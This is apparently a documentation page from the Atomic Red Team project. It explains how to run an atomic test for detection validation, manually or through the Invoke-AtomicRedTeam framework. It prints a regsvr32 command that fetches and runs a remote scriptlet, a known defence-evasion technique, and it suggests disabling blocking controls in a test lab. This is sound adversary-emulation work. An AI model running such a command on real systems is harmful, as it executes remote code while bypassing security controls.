# Things to Consider before Execute an Atomic Test
* Get Permission
* Use a test lab (download windows VM, Detection Lab or Splunk Attack Range)
* Use a reperesentative test system
* Consider disabling blocking controls

# Execute an Atomic Test Manually

We could browse through the list of available atomic tests and pick one to execute like [the one below](https://github.com/redcanaryco/atomic-red-team/blob/master/atomics/T1218.010/T1218.010.md#atomic-test-1---regsvr32-local-com-scriptlet-execution).

![image](https://user-images.githubusercontent.com/22311332/89957415-92d29980-dbf4-11ea-888d-dfa5fce7cfc3.png)

This test is pretty straight forward, we see that there is just one attack command that we should execute from the command prompt to emulate this attack. We can simply copy and paste the command (after substituting in the #{filename} input argument as follows:
```
regsvr32.exe /s /u /i:https://raw.githubusercontent.com/redcanaryco/atomic-red-team/master/atomics/T1218.010/src/RegSvr32.sct scrobj.dll
```

After execution, what does your security solution observe?
- You may see a file modification in the user’s profile.
- You may detect network connections made by regsvr32.exe to an external IP.
- There may be an entry in the proxy logs.
- You may observe the scrobj.dll loading on Windows.
- Or you might not observe any behavior on the endpoint or network.

This is why we test! We want to identify visibility gaps and determine where we need to make improvements.

# Execute an Atomic Test with and Execution Framework

There are a variety of [Execution Frameworks](https://github.com/redcanaryco/atomic-red-team/tree/master/execution-frameworks) that automate the execution of the atomic tests defined in this repository. The most actively maintained and feature rich execution framework is the PowerShell [Invoke-AtomicRedTeam](https://github.com/redcanaryco/invoke-atomicredteam) framework. It works cross-platform for executing atomic tests locally or on remote machines. 
